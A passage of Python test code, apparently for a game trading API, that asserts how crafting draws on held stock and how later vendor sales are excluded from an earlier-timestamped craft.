    # a craft now uses the stock held: no vendor buy
    r = a.post("/api/trades/craft", json={"recipe_id": 900, "crafts": 1})
    assert r.status_code == 201 and len(r.json()["trade_ids"]) == 2, r.text
    # held then and sold since: the units sold later cannot go into the craft either
    sale = _trade("vendor_sell", 4, 10, sku_id=3, ts="2026-12-18T12:00:00Z")
    assert a.post("/api/trades", json=sale).status_code == 201
    r = a.post("/api/trades/craft", json={**craft, "ts": "2026-12-18T11:00:00Z", "crafts": 3})
    assert r.status_code == 201 and len(r.json()["trade_ids"]) == 3, r.text  # buys 3, as before
